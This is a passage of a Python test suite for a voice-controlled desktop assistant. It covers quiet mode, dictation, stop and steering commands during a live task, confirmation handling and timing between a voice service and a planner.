    shown = any(m.get("t") == "saying" and m["text"] == "Max won." for m in s.pushed); here(s, "You can talk again."); return was == "hush" and shown and not s.told and [g for g, _ in ran] == ["Go to home."] and s.mode == ""
def yes_counts_while_quiet():
    s, ran, _ = moded(); here(s, "Quiet mode."); t, out = asked(s); time.sleep(s.pending["reads"]); hear(s, "Yes."); t.join(2); return out == [True]
def quiet_and_more_is_no_yes():
    """What stands behind "be quiet and" is done, but it is no yes to a question that waits. A stop there still counts."""
    def says_it(text, quiet=False, alone=True):          # alone: with this PC's own ears, else with the live voice
        s, ran, _ = moded(); s.alone, s.mode = alone, "hush" if quiet else ""; t, out = asked(s); now = time.perf_counter(); s.pending["put"] = now - 9
        s.voice.hush, s.voice.go_on, s.ears.peak = lambda: None, lambda: None, 0.0
        (s.turn_here if alone else s.here)(text, now - .5, now); time.sleep(.3); got = list(out); s.answer(False, "test"); t.join(2); return got
    let = [says_it(x, x[0] == "Y", a) for x in ("Be quiet and delete it.", "Stop talking and delete it now.", "Be quiet and send it.", "You can talk again and delete it.") for a in (True, False)]
    s, ran, _ = moded(); here(s, "Be quiet and go to home."); time.sleep(.3)
    plain, no, open_ = says_it("Delete it."), says_it("Be quiet and cancel that."), says_it("Be quiet and don't delete it.")
    return let == [[]] * 8 and plain == [True] and no == [False] and open_ != [True] and s.mode == "hush" and [g.strip(".").lower() for g, _ in ran] == ["go to home"] or print("   ", let, plain, no, open_, ran)
def quiet_and_a_request_beside_a_question_that_waits():
    """"Be quiet and go to home" while it asks something that can wait, like whether the call goes on: the request runs, and nobody said yes."""
    def says_it(text, how):
        s, ran, _ = moded(); s.alone, out, gone = how == "ears", [], threading.Event(); s.voice.hush, s.voice.go_on, s.ears.peak = lambda: None, lambda: None, 0.0
        t = threading.Thread(target=lambda: out.append(s.wanted("Delete order", "Standing mat", gone=gone, once=True)), daemon=True); t.start()
        while not s.pending: time.sleep(.001)
        now = time.perf_counter(); s.pending["put"] = now - 9; asked_ = []; s.errand = lambda text, *a, **k: asked_.append(text) or dict(status="done")
        s.written(text) if how == "typed" else s.turn_here(text, now - .5, now)
        time.sleep(.3); later = not s.pending; wants = asked_ + [g for g, _ in ran] + [x for x in [s.piece[0]] if x]; gone.set(); s.answer(False, "test"); t.join(2); return later, list(dict.fromkeys(x.strip(".").lower() for x in wants)), out
    got = [says_it("Be quiet and go to home.", x) for x in ("ears", "typed")] + [says_it("Be quiet and delete it.", "ears")]
    return got[0] == (True, ["go to home"], [None]) and got[1][1:] == (["go to home"], [None]) and got[2] == (False, [], [None]) or print("   ", got)
def dictation_types_and_ends():
    import dictate
    def typed(untouched):               # whether somebody moves the real mouse of this PC right now must not decide it: then the last sentence stays, as it should, and the test failed
        s, ran, page = moded(); was, dictate.Box.untouched = dictate.Box.untouched, lambda box: untouched
        try:
            here(s, "Just type everything I say till I say done.")
            for t in ("Delete the old one.", "Um, new line, open YouTube tomorrow.", "Send it to Sam.", "Scratch that."): here(s, t); hear(s, t); hand(s, t)
            here(s, "Done."); hear(s, "Done."); time.sleep(.2); return page.text if s.mode == "" and not ran and s.jobs.empty() else None
        finally: dictate.Box.untouched = was
    return (typed(True), typed(False)) == ("Delete the old one.\nopen YouTube tomorrow.", "Delete the old one.\nopen YouTube tomorrow. Send it to Sam.")
def dictation_opens_once():
    import io
    said = "Type what I say: Open the Canary folder."
    for early in (True, False):
        s, p = fresh(), Page()
        s.desktop, s.terppilot.risk = Fake(current=lambda: p), lambda step, w: None
        s.ears.best, s.file, s.log = True, io.StringIO(), Session.log.__get__(s)
        if early:
            hear(s, said); hand(s, said)
            if s.dictation.on or p.text or not s.jobs.empty(): return False
        here(s, said)
        if s.mode != "dictate" or p.text != "Open the Canary folder.": return False
        hear(s, said); hand(s, said); here(s, "Done.")
        hear(s, said); hand(s, said)               # even when the service repeats it after he is done
        if s.mode or not s.jobs.empty() or s.sure_of() or "Canary" in s.file.getvalue() + str(s.recent): return False
        kept = []; s.passed_on = kept.append
        s.on_voice("handoff", dict(id="next", text="Go home.", talk=[("user", said), ("assistant", "Ready."), ("user", "Go home.")]))
        if kept[0]["talk"] != [("assistant", "Ready."), ("user", "Go home.")]: return False
    return True
def dictation_passed_on_in_pieces():
    """A late request can have just the words that were dictated, without the opening."""
    import io, voice
    s, p, got = fresh(), Page(), []
    s.desktop, s.terppilot.risk = Fake(current=lambda: p), lambda step, w: None
    s.file, s.log, s.passed_on = io.StringIO(), Session.log.__get__(s), got.append
    v = voice.Voice(s.on_voice)            # just the event decoder, no connection
    def request(which, line, *talk):
        v.realtime("itemAdded", dict(item=dict(type="handoff_request", handoff_id=which, input_transcript=line,
                   active_transcript=[dict(role=who, text=text) for who, text in talk])))
    body = "Open the Canary folder."
    said = "Type what I say: " + body
    request("first", body, ("user", said))
    request("short", "Canary folder", ("user", said), ("assistant", "Ready."))
    here(s, said)
    if p.text != body or s.mode != "dictate": return False
    v.realtime("transcript/delta", dict(role="user", delta="Send Canary"))
    s.dictation.drop()
    part = "Send Canary the note."
    request("early", part, ("user", part))      # after he let go but before the final words
    v.realtime("transcript/done", dict(role="user", text=part))
    request("late", part, ("user", part))
    if got or not s.jobs.empty() or "canary" in (s.file.getvalue() + str((s.traced, s.raw, s.turn, s.recent, s.kept))).lower(): return False
    before, ready, now = ("user", "Keep the folder open."), ("assistant", "Ready."), ("user", "Go home.")
    request("next", now[1], before, ready, ("user", said), ("user", part), now)
    if len(got) != 1 or got.pop()["talk"] != [before, ready, now]: return False
    # He really did repeat the same words. Allow the new one, never the earlier request again.
    v.realtime("transcript/done", dict(role="user", text=part))
    request("late", part, ("user", part))
    request("new", part, ("user", part), ready, ("user", part))
    if s.quiet: s.quiet.cancel()
    return len(got) == 1 and got[0]["id"] == "new" and got[0]["talk"] == [ready, ("user", part)]
def dictation_cannot_answer():
    s = fresh()
    s.mode = "dictate"
    part(s, "Yes")
    s.mode = ""
    t, out = asked(s)
    try:
        s.pending["put"] = time.perf_counter() - 5
        s.on_voice("heard", dict(text="Yes.", final=True))
        hand(s, "Yes.")
        return bool(s.pending) and not out and not s.recent and s.jobs.empty()
    finally:
        s.answer(False, "test")
        t.join(2)
def no_dictation_into_a_terminal():
    s, ran, page = moded("Type in the terminal"); here(s, "Start dictating."); return s.mode == "" and page.text == ""

def soon(there, most=8.0):
    end = time.perf_counter() + most
    while not there() and time.perf_counter() < end: time.sleep(.02)
def advice_goes_to_the_thinker():       # the live voice likes to answer these itself; on 2026-12-22 it did so four times out of four
    for _ in range(6):                  # he goes on before the app stops waiting for more. A PC that holds these calls up longer than that makes another talk of it, so then it is done again
        s, ran = tried(True); s.voice.kind, facts = "chatgpt", []; s.voice.know = facts.append
        a = time.perf_counter(); here(s, "I never have time to edit my videos."); soon(s.jobs.empty); b = time.perf_counter(); here(s, "Should I hire an editor?", 1.0); soon(lambda: facts); early = not ran and len(facts) == 1
        if not facts or b - a < .3 and time.perf_counter() - b < 1: break
    here(s, "or build an AI pipeline first.", 1.0); soon(lambda: ran); time.sleep(.3)        # not a fixed wait: on a busy PC that is too short for one and too long for the other
    small = tried(True)[0]; small.voice.kind, other = "chatgpt", []; small.voice.know = other.append; here(small, "How is it going with you today?")
    return early and len(facts) == 1 and [g for g, _ in ran] == ["I never have time to edit my videos. Should I hire an editor? or build an AI pipeline first."] and not other
def advice_while_the_first_half_is_not_taken_up():      # on a busy PC the second half was put aside, and nobody came back to it (2026-12-23)
    free = threading.Event(); s, ran = tried(True, busy=free); s.voice.kind, facts = "chatgpt", []; s.voice.know = facts.append
    here(s, "I never have time to edit my videos."); waits = not s.jobs.empty(); here(s, "Should I hire an editor?", 1.0); told = len(facts) == 1; free.set(); soon(lambda: ran)
    return waits and told and [g for g, _ in ran] == ["I never have time to edit my videos. Should I hire an editor?"]
def joined_advice_outlives_the_first_preview():
    """The first job is still queued when its original expiry beats the joined question's timer."""
    import app
    from unittest.mock import patch
    first, second = "I never have time to edit my videos.", "Should I hire an editor?"
    for retired in (False, True):
        s, timers, now = fresh(), [], 1000.
        s.voice.kind = "chatgpt"
        class Timer:
            def __init__(self, delay, fn, args=()): self.at, self.fn, self.args = now + delay, fn, args
            def start(self): timers.append(self)
        clock = Fake(**dict(vars(time), perf_counter=lambda: now))
        threads = Fake(**dict(vars(threading), Timer=Timer))
        with patch.object(app, "time", clock), patch.object(app, "threading", threads):
            s.here(first, now - 2, now)
            head = s.head
            if not head or s.jobs.qsize() != 1: return False
            now += 2.25
            s.here(second, now - 1.25, now)
            if retired: s.epoch += 1
            while timers:
                tick = min(timers, key=lambda t: t.at)
                timers.remove(tick)
                if tick.at > 1010: return False
                now = tick.at + .001
                tick.fn(*tick.args)
            if s.jobs.qsize() != 1 or head.waits: return False
            _, original, _, queued = s.jobs.get_nowait()
            if queued is not head or queued.wait(original, lambda: False) != (None if retired else first + " " + second, True): return False
    return True

def a_fact_for_the_voice_never_waits():     # it once waited for an answer that only the thread it held up could read: 25 s of nothing
    import voice; v = voice.Voice(lambda *a: None); sent = []; v.live, v.thread, v.p, v.send = True, "t", 1, sent.append
    a = time.perf_counter(); v.know("a fact"); quick = time.perf_counter() - a < .1 and len(sent) == 1
    def closed(m): raise OSError("closed")
    v.send = closed; v.know("another"); return quick

def talk_right_after_silent_waits_for_the_voice():     # both connected at once, and 25 s later the first one, which had given up, ended the call of the second
    import silent
    s, calls, up = fresh(), [], threading.Event(); s.door, s.timers, was, silent.on = threading.Lock(), Fake(poke=0), silent.on, False
    s.voice.lost, s.voice.connect = lambda e: "up" not in calls, lambda: (calls.append("connect"), up.wait(5), calls.append("up")); s.finish, s.open = lambda *a, **k: None, lambda *a: calls.append("talk")
    try:
        one = threading.Thread(target=s.silence, daemon=True); one.start(); waits(lambda: calls, 3); two = threading.Thread(target=s.start, args=("offer", None), daemon=True); two.start(); time.sleep(.2); up.set(); one.join(3); two.join(3)
        s.silence(); return calls == ["connect", "up", "talk"] or print("   ", calls)
    finally: silent.on = was
def a_voice_that_gave_up_ends_only_its_own():
    import chatgpt, voice
    def tries(newer):
        v = voice.Voice(lambda *a: None); v.live, ended, first = True, [], Fake(stdout=[]); v.rpc, v.send, v.listen, v.end = lambda *a: {}, lambda m: None, lambda p: None, ended.append
        def gives_up(rpc):
            if newer: v.p = newer
            raise RuntimeError("account/read: no answer")
        kept = chatgpt.account, chatgpt.app_server, chatgpt.checked; chatgpt.account, chatgpt.app_server, chatgpt.checked = lambda: None, lambda: first, gives_up
        try: v.connect()
        except RuntimeError: return ended == [first], v.live
        finally: chatgpt.account, chatgpt.app_server, chatgpt.checked = kept
    return tries(None) == (True, False) and tries(Fake()) == (True, True)

def a_stop_is_heard_while_the_ears_write():        # they put a new phrase in while it looked through the old ones: an error, and the stop was never carried out
    import app
    s, now, real = fresh(), time.perf_counter(), words.quiets; s.traced.extend([(now, ["one"], True), (now, ["two"], True)])
    def quiets(text): s.traced.append((now, ["three"], True)); return real(text)
    app.words.quiets = quiets
    try: return s.was_played("stop") is False
    except RuntimeError as e: print("   ", e)
    finally: app.words.quiets = real

def two_things():        # the first of the two was taken for chatter, and only the second was done
    s, ran = tried(True); here(s, "Two things. One, go mute the radio."); soon(s.jobs.empty); here(s, "And then open my notes.", .4); settle(.9)
    return [g for g, _ in ran] == ["Two things. One, go mute the radio. And then open my notes."]
def the_rest_is_still_to_come():        # "search in the search box for some..." searched for "box for some"
    s, ran = tried(True); here(s, "Can you search in the search box for some..."); settle(.8); return not ran and s.jobs.empty()
def press_is_an_order():        # the voice only talked about it, and nobody pressed anything
    s = fresh(); hear(s, "Press the archive tab instead"); s.closed = s.wrote = time.perf_counter() - 2; return s.overdue() == "Press the archive tab instead"
def thinks_then_draws():        # "look at this picture and draw me a diagram of it": the thinker answered that it cannot draw
    s, drew = fresh(), []; s.host.addons = {"draw": 1}; s.terppilot.window = None; s.terppilot.serve = lambda step, w: drew.append(step)
    r = s.drawn("Look at this photo closely and sketch me a diagram of it", dict(status="answer", say="Four bosses, a thousand teams."))
    plain = s.drawn("Is this diagram right?", dict(status="answer", say="Yes."))
    return r["status"] == "done" and "Four bosses" in drew[0]["diagram"] and len(drew) == 1 and plain["say"] == "Yes."
def said_like_news_but_meant_as_a_change():       # "Priya actually wants five of those" is no command by its words, and the live voice then only chatted about it
    s, ran = tried(True); here(s, "Priya actually wants five of those mats."); time.sleep(.9)
    t, other = tried(True); here(t, "My mom wants a new phone."); here(t, "I want five minutes of quiet."); settle(.9)
    return [g for g, _ in ran] == ["Priya actually wants five of those mats."] and not other
def half_a_second_version_replaces_nothing():       # "No wait. Make that 4." once became "three no wait make that"
    clean = words.clean; said = clean("No wait. Make that 4.")
    return (words.caught_up(said, clean("three no wait make that")) == (["no", "wait", "make", "that"], False) and words.caught_up(said, clean("three no wait make that four")) == (["no", "wait", "make", "that", "four"], True)
            and words.caught_up(clean("actually make it 6"), clean("actually make it"))[1] is False and words.caught_up(clean("what is 40 sounds 12"), clean("what is 47 times 12"))[1])

def taken_back_is_told_unless_something_new_began():     # the page showed it as done and took it back a moment later
    def run(**now):
        s = fresh(); s.voice.sure = True; s.terppilot.late = lambda free: "VIP went back to how it was, so it did not work." if free() else ""
        [setattr(s, k, v) for k, v in now.items()]; s.look_on(1); return s.told, [m for m in s.pushed if m.get("t") == "result"]
    told, shown = run()
    return told == ["VIP went back to how it was, so it did not work."] and shown[0]["status"] == "unproven" and run(active="job") == ([], []) and run(epoch=2) == ([], []) and run(ears=Fake(talking=True)) == ([], [])

# ---- one request after another, with the timing of a real call ----
def stop_origin(end, due, ready, delivered, already):
    """Exclude only the feeder's oversleep. A slow prior callback or a Stop
    triggered by an earlier partial must still count against the deadline."""
    return end if already else end + max(0, delivered - max(ready, due))

def spoken(s, *phrases, ears=True, lag=.9, closes=True, time_stop=False):
    """He says these, each some seconds after the one before was over: 0.2 s a word. This PC's ears have a phrase a quarter of a second after its end, the voice service writes each word down `lag`
    after it was said and passes the phrase on a little after that. closes: it ends its turn after each phrase, otherwise all of them are one turn. Gives when the last word was over."""
    events, at, written = [], 0.0, ""
    for gap, text in phrases:
        begin, parts_ = at + gap, text.split(); at = begin + .2 * len(parts_)
        def talks(on, s=s): s.ears.talking, s.ear = on, None if on else time.perf_counter()
        events += [(begin, lambda: talks(True)), (at, lambda: talks(False))]
        events += [(at + .25, lambda text=text, a=begin, b=at: s.here(text, t0 + a, t0 + b))] if ears else []
        for i in range(len(parts_)): events.append((begin + .2 * (i + 1) + lag, lambda t=(written + " " + " ".join(parts_[:i + 1])).strip(): part(s, t)))
        full = (written + " " + text).strip(); events.append((at + lag + .3, lambda text=text: hand(s, text)))
        if closes: events.append((at + lag + .5, lambda full=full: s.on_voice("heard", dict(text=full, final=True))))
        written = "" if closes else full
    t0 = time.perf_counter()
    end, epoch = t0 + at, s.epoch if time_stop else None
    # The last local transcript, or the service's last word before handoff.
    due = at + (.25 if ears else lag) if time_stop else None
    for t, what in sorted(events, key=lambda x: x[0]):
        ready = time.perf_counter()
        time.sleep(max(0, t0 + t - ready))
        if t == due:
            end = stop_origin(end, t0 + t, ready, time.perf_counter(), s.epoch != epoch)
        what()
    return end

def steer_game():
    from app import LiveTask, Head
    s = fresh()
    s.active = "All right. I want you to win this game of chess."
    s.going = Head(s.active)
    s.going.begun, s.going.ended = True, time.perf_counter() - 38
    s.terppilot.live_task, s.terppilot.gone = LiveTask(s.epoch), lambda: False
    return s

def stop_playing_the_active_game():
    s = steer_game()
    s.settled("Stop playing", time.perf_counter(), preview=True)
    if s.terppilot.halted: return False
    hear(s, "Stop playing music.")
    if s.terppilot.halted: return False
    for text, expected in (("Stop playing.", []), ("Stop this game!", []),
                           ("Stop playing this game.", []), ("Stop playing the game!", []),
                           ("Stop playing and open Notepad.", ["open Notepad."]),
                           ("Stop playing chess, then open Calculator.", ["open Calculator."]),
                           ("Stop playing chess, then explain the phases of the moon.", ["explain the phases of the moon."]),
                           ("Stop playing chess, then read the next paragraph.", ["read the next paragraph."]),
                           ("Stop playing chess, then what time is it?", ["what time is it?"]),
                           ("Stop playing the game of chess.", []), ("Stop playing the chess game.", []),
                           ("Stop chess and open Notes.", ["open Notes."]),
                           ("Stop playing an open notepad.", [])):
        for path in ("handoff", "final", "both"):
            s = steer_game()
            if path == "both":
                now = time.perf_counter()
                s.here(text, now - .5, now)
            if path == "final":
                hear(s, text); hand(s, text)
            else:
                part(s, text); hand(s, text); hear(s, text)
            if not s.terppilot.halted or [job[1] for job in s.jobs.queue] != expected: return False
    s = steer_game()
    if s.cancellation("Stop playing and open Notepad.", s.active, asked=True) is not None: return False
    for text in ("Stop playing music.", "Don't stop playing.", 'Type "Stop playing."', "Stop playing after this move."):
        s = steer_game()
        if s.called_off(text, time.perf_counter()) is not None or s.terppilot.halted: return False
    s = steer_game()
    s.active = "Finish filling the form."
    if s.called_off("Stop chess and open Notes.", time.perf_counter()) is not None: return False
    return s.called_off("Stop playing.", time.perf_counter()) is None and not s.terppilot.halted


def a_game_stop_needs_its_whole_turn():
    from unittest.mock import patch
    for final, halt in (("Stop playing the chess game.", True), ("Stop playing the chess game video.", False),
                        ("Don't stop playing chess and open Notes.", False)):
        s = steer_game()
        prefix = "Stop playing chess and open Notes" if final.startswith("Don't") else "Stop playing the chess game"
        with patch.object(threading.Timer, "start", lambda t: None):
            part(s, prefix)
        if s.terppilot.halted: return False
        timer = s.quiet
        timer.function(*timer.args, **timer.kwargs)
        if s.terppilot.halted: return False
        s.on_voice("heard", dict(text=final, final=True))
        if s.terppilot.halted != halt or not s.jobs.empty(): return False
    for text in ('Stop playing “Chess”', 'Type "Stop chess and open Notes"', "Don’t stop playing the chess game.",
                 "Stop playing chess music.", "Stop the game of chess after this move."):
        if s.cancellation(text, "Play chess.") is not None: return False
    return True


def live_feedback_is_not_a_job():
    s = steer_game()
    now = time.perf_counter()
    s.here("Without cheating.", now - .6, now)
    fair = s.terppilot.live_task.hints[0]
    # The service passes back the original goal plus the new words.
    whole = s.active + " Without cheating."
    part(s, whole); hand(s, whole); hear(s, whole)
    s.here("Faster, bro.", now + .1, now + .5)
    hear(s, "Faster, bro."); hand(s, "Faster, bro.")
    rule, pace = s.terppilot.live_task.hints
    return bool(fair and rule == fair and pace and s.jobs.empty() and not s.going.added and not s.terppilot.halted)

def live_feedback_without_a_local_preview():
    service = steer_game()
    hear(service, "Faster, bro.")
    if not service.terppilot.live_task.fast or not service.jobs.empty(): return False
    hear(service, "Slow down.")
    if service.terppilot.live_task.fast: return False
    s = steer_game()
    for text in ("Without cheating.", "Faster, bro."):
        part(s, text); hand(s, text); hear(s, text)
    return all(s.terppilot.live_task.hints) and s.jobs.empty() and not s.going.added

def pace_and_a_constraint_in_one_breath():
    for text, fast in (("Without cheating. Faster, bro.", True),
                       ("Quick question, play faster without cheating.", True),
                       ("Play faster but do not cheat.", True),
                       ("One second, play faster without cheating.", True),
                       ("Actually, can you play faster without cheating?", True),
                       ("Without cheating. Keep playing, but do it faster.", True),
                       ("Keep playing, but do it faster and without cheating.", True),
                       ("Can you play faster without cheating?", True),
                       ("Faster, but don't cheat.", True),
                       ("No engine help and go a little bit faster.", True),
                       ("Please slow down and play fair.", False)):
        for route in ("local", "service", "offline"):
            s = steer_game()
            task = s.terppilot.live_task
            if route == "offline":
                s.alone, s.onset = True, time.perf_counter()
                s.deliver_turn(text, s.onset, s.epoch, s.speech_cut, None)
            else:
                if route == "local":
                    now = time.perf_counter()
                    s.here(text, now - .5, now)
                    if not all(task.hints): return False
                part(s, text); hand(s, text); hear(s, text)
            if not all(task.hints) or task.fast != fast or task.switched or s.terppilot.halted: return False
            if not s.jobs.empty() or not s.going or s.going.added: return False
    for text in ("Play Faster by someone", "Faster and open Notes", "Faster and slower",
                 "Don't play faster", "Without cheating then go faster", "Faster but",
                 "Play Fair and Square by someone", "Keep playing but don't go faster"):
        s = steer_game()
        task = s.terppilot.live_task
        if s.steer(text, time.perf_counter()) or task.fast or any(task.hints): return False
    # The pause is meaningful even though words.clean removes its punctuation.
    for punctuation in ("…", "..."):
        for offline in (False, True):
            s = steer_game()
            task = s.terppilot.live_task
            unfinished = "Play faster without cheating" + punctuation
            if s.steer(unfinished, time.perf_counter()): return False
            if offline:
                s.alone, s.onset = True, time.perf_counter()
                s.deliver_turn(unfinished, s.onset, s.epoch, s.speech_cut, None)
            else:
                part(s, unfinished); hand(s, unfinished); hear(s, unfinished)
            if task.switched or task.fast or any(task.hints) or not s.jobs.empty(): return False
            complete = "Play faster without cheating."
            if offline:
                s.onset = time.perf_counter()
                s.deliver_turn(complete, s.onset, s.epoch, s.speech_cut, None)
            else:
                hear(s, complete); hand(s, complete)
            if not task.fast or not all(task.hints) or task.switched: return False
            if not s.jobs.empty(): return False
    for text, fair in (("Play fair and square.", True), ("Play fairly.", True),
                       ("Play fair and square, no cheating.", True), ("Go faster and speed it up.", False),
                       ("Keep playing, but do it faster.", False), ("You can go faster.", False)):
        s = steer_game()
        part(s, text); hand(s, text); hear(s, text)
        task = s.terppilot.live_task
        if task.switched or not s.jobs.empty() or not task.hints[0 if fair else 1]: return False
    return True


def offline_steering_does_not_widen_consent():
    s = steer_game()
    s.alone = True
    for text in ("Without cheating.", "Go faster, please."):
        s.onset = time.perf_counter()
        s.deliver_turn(text, s.onset, s.epoch, s.speech_cut, None)
    if not all(s.terppilot.live_task.hints) or not s.jobs.empty(): return False
    s = steer_game()
    for text in ("Type faster, bro", "After this open Notes", "Next, go to the store", "Stop", "Yes", "Don't go faster"):
        if s.steer(text, time.perf_counter(), confirmed=True): return False
    if s.steer("Play faster by someone", time.perf_counter()) or any(s.terppilot.live_task.hints): return False
    for change in (dict(mode="dictate"), dict(mode="hold"), dict(pending=dict(what="Create")), dict(epoch=2)):
        s = steer_game()
        vars(s).update(change)
        if s.steer("Open Notepad", time.perf_counter(), confirmed=True) or s.steer("Faster", time.perf_counter()): return False
    return True

def steering_replay_keeps_only_the_new_command():
    # The service can repeat the active order or a hint already heard here.
    # Only the new command should take the hands, once, in either event order.
    game, hint, command = "Play this bot.", "Faster, bro.", "Open Calculator."
    ok = True
    for first, preview in ((game, ""), (game, command), (hint, hint), ("", command)):
        for final_first in (False, True):
            s = steer_game()
            s.active = s.going.text = game
            s.handed = words.clean(game)
            if preview:
                now = time.perf_counter()
                s.here(preview, now - .4, now)
                ok &= not s.terppilot.halted and s.jobs.empty()
                ok &= s.terppilot.live_task.fast == (preview == hint)
            text = (first + " " + command).strip()
            if final_first:
                hear(s, text)
                hand(s, text)
            else:
                part(s, text)
                hand(s, text)
                s.on_voice("heard", dict(text=text, final=True))
            hand(s, text)   # a duplicate tool request is not a second utterance
            ok &= s.terppilot.halted and s.terppilot.live_task.switched
            ok &= [j[1] for j in s.jobs.queue] == [command]
    return ok


def a_final_hint_belongs_only_to_the_task_that_heard_it():
    from app import Head, LiveTask
    ok = True
    for next_task in ("", "Draft a report."):
        s = steer_game()
        hint = "Faster, bro."
        hear(s, hint)       # no local preview or tool request before the game ends
        ok &= s.terppilot.live_task.fast and s.jobs.empty()
        s.active = s.going = s.terppilot.live_task = None
        if next_task:
            # Normal completion does not bump the Stop epoch.
            s.active, s.going = next_task, Head(next_task)
            s.going.begun, s.going.ended = True, time.perf_counter()
            s.terppilot.live_task = LiveTask(s.epoch)
        hand(s, hint)
        ok &= s.jobs.empty() and not s.terppilot.halted
        if next_task:
            ok &= not s.terppilot.live_task.fast and not s.going.added
            hear(s, hint)   # saying it again to the next task is intentional
            hand(s, hint)
            ok &= s.terppilot.live_task.fast and not s.going.added and s.jobs.empty()
    return ok


def punctuation_only_final_finishes_its_own_direction():
    from app import LiveTask
    text = "Play faster without cheating"
    for mark in ("…", "..."):
        for variant in ("complete", "unfinished", "extended", "another job", "stop"):
            s = steer_game()
            task = s.terppilot.live_task
            part(s, text + mark); hand(s, text + mark)
            if any(task.hints) or task.switched or not s.jobs.empty(): return False
            if variant == "another job":
                s.terppilot.live_task, s.active = LiveTask(s.epoch), "A different game."
            if variant == "stop":
                s.speech_cut += 1
            end = {"unfinished": mark, "extended": " at the next game."}.get(variant, ".")
            s.on_voice("heard", dict(text=text + end, final=True))
            if variant == "complete":
                if not task.fast or not all(task.hints): return False
                hand(s, text + end)
            elif any(task.hints) or any(s.terppilot.live_task.hints): return False
            if task.switched or s.terppilot.halted or not s.jobs.empty(): return False
    return True


def live_switches_and_side_commands():
    for command in ("Hey, I need you to pull up Calculator.", "Switch gears, summarize the quarterly report.",
                    "One second, open Calculator.", "Quick question, what time is it?",
                    "Could you set an alarm for seven?", "Remind me to walk the dog in ten minutes."):
        s = steer_game()
        part(s, command); hand(s, command); hear(s, command)
        if not s.terppilot.halted or [j[1] for j in s.jobs.queue] != [command]: return False
    s = steer_game()
    for text in ("Please next open Calculator", "Actually make it blue", "Instead don't send it",
                 "When you're done, summarize the quarterly report.", "Switch gears after this."):
        if s.steer(text, time.perf_counter(), confirmed=True): return False
    for text in ("Play faster and slower.", "Play slower but play faster.", "Play ‘Faster’",
                 "Play 'Faster'", 'Play "Faster"', "“Play faster”"):
        s.steer(text, time.perf_counter(), confirmed=True)
        if s.terppilot.halted or any(s.terppilot.live_task.hints) or not s.jobs.empty(): return False
    sounds = []
    s.sounded = sounds.append
    s.desktop = Fake(current=lambda: None)
    s.active = s.going.text = "Play a full game of chess."
    text = "Pause the music."
    s.jobs.put((s.epoch, "Play some music.", [], None))
    if s.sound_only(text) or s.steer(text, time.perf_counter(), confirmed=True): return False
    s.jobs.get_nowait()
    part(s, text); hand(s, text); hear(s, text)
    return (waits(lambda: sounds, 1) and [step["act"] for step in sounds] == ["pause"]
            and not s.terppilot.halted and s.jobs.empty())


def switch_during_a_slow_answer():
    s, did = working(long="never", think=.01)
    run, waiting, dropped = s.terppilot.run, threading.Event(), threading.Event()
    spoken = []
    s.speak = spoken.append
    question, command = "Explain how the sun works.", "Open Calculator."
    def plan(*args, **kwargs):
        r = run(*args, **kwargs)
        if r and words.clean(did[-1][0]) == words.clean(question):
            return dict(status="think", steps=[], calls=1, say="")
        return r
    def answer(*args):
        s.pondering = True
        waiting.set()
        dropped.wait(4)
        return "Late answer"
    s.terppilot.run, s.think = plan, answer
    s.thinker = Fake(drop=dropped.set)
    try:
        part(s, question); hand(s, question); hear(s, question)
        if not waiting.wait(2): return False
        part(s, command); hand(s, command); hear(s, command)
        return (dropped.wait(1) and waits(lambda: len(did) >= 2, 2)
                and [words.clean(t) for t, _ in did] == [words.clean(question), words.clean(command)]
                and "Late answer" not in str(s.pushed) and not any(t != "Done." for t in spoken) and s.jobs.empty())
    finally:
        dropped.set()


def new_command_takes_the_hands():
    s, did = working(long="chess", takes=15, think=.01)
    game = "Win this game of chess."
    part(s, game); hand(s, game); hear(s, game)
    if not waits(lambda: did, 3): return False
    for text in ("Without cheating.", "Faster, bro.", "Open Calculator."):
        part(s, text); hand(s, text); hear(s, text)
    return waits(lambda: len(did) >= 3, 2) and [words.clean(t) for t, _ in did] == [words.clean(game), ["stopped"], ["open", "calculator"]] and s.jobs.empty()

def working(long="form", takes=6.0, think=.3):
    """A call whose stand-in for the planner compares the words as the real one does, and is at the request with `long` in it until it is stopped. Gives what began and what was stopped, and when."""
    s = watched(); s.voice.sure, s.desktop, s.goals, s.thinker = True, Fake(current=lambda: None), 0, None; s.tell = s.speak = lambda t: None; s.done_quietly = lambda *a: None; did = []
    def run(goal, w, n, d, talk, quick=False, second=None, head=None, late=None):
        s.terppilot.halted = False
        while head:
            goal, sure = head(goal)
            if goal is None: return None
            if sure: break
        if quick and "sales" in goal: return None           # as in the real one: some short ones turn out to be nothing for here
        begun = time.perf_counter()
        if not quick: time.sleep(think); second = second or late; goal = second and second() or goal
        did.append((goal, begun)); end = time.perf_counter() + (takes if long in goal else 0)
        while time.perf_counter() < end and not s.terppilot.halted: time.sleep(.01)
        if s.terppilot.halted: did.append(("stopped", time.perf_counter()))
        return dict(status="stopped" if s.terppilot.halted else "done", say="Done.", quick=True, steps=[1], calls=0, first_action_ms=1)
    s.terppilot.run = run; threading.Thread(target=s.work, daemon=True).start(); return s, did
def together(cases, one):
    """All of these calls at the same time, because most of each is waiting."""
    out = {}; ts = [threading.Thread(target=lambda c=c: out.update({c: one(*c)}), daemon=True) for c in cases]; [t.start() for t in ts]; [t.join(40) for t in ts]
    bad_ = [(c, out.get(c)) for c in cases if out.get(c) is not True]
    for case, result in bad_:
        print(f"FAIL {one.__qualname__} {case!r}: {result!r}")
    return not bad_
PAIRS = (("Set the monitor arm to three.", "How much do the brass gears cost?"), ("Add an order for a lamp.", "Is Priya in that list?"), ("Open the sales report.", "What was the best month?"), ("Add an order for a lamp.", "Set the desk to five."),
         ("Put on some jazz.", "I think the second one is nicer."), ("Close the calculator.", "Which of these is the cheapest?"))
def question_after_an_order_is_what_runs():         # the order ran a second time and the question was lost: it was compared with the words of the order before it
    def one(first, then, gap):
        s, did = working("nothing"); spoken(s, (0, first), (gap, then)); time.sleep(1); ran = [words.clean(g) for g, _ in did]; return ran == [words.clean(first), words.clean(then)] or ran
    return together([(*p, 2.5) for p in PAIRS] + [(*PAIRS[1], 9.0)], one)
def words_after_a_pause_do_not_run_the_first_ones_again():
    s, did = working("nothing", think=.8); spoken(s, (0, "Put on Golden Hour."), (1.3, "by the brass band."), closes=False); settle(1.5); return [g for g, _ in did].count("Put on Golden Hour.") == 1
def planned():
    """A call with the planner itself. The model is a stand-in that presses for what it is told the goal is, twenty times for the form. Gives what was pressed for and what was told."""
    import json as j, re, pilot as L
    s, _ = working(); pressed_, told = [], []
    class Brain:
        long, name, slow, dropped = 10 ** 9, "b", False, False
        def ask(b, text, feed, picture=None):
